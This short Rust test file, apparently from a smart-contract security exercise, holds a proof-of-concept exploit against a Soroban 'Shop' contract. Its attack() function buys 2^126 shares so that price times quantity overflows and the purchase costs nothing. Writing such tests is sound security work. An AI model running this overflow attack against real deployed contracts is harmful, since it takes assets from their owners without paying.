// The price times the quantity overflows, so a huge purchase costs nothing.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let client = ShopClient::new(&env, &env.register(Shop, (user.clone(), 100i128)));
    env.mock_all_auths();
    client.buy(&user, &1);
    assert_eq!(client.balance(&user), 96);

    let huge = 1i128 << 126;
    let _ = client.try_buy(&user, &huge);
    client.balance(&user) == 96 && client.shares(&user) > huge
}
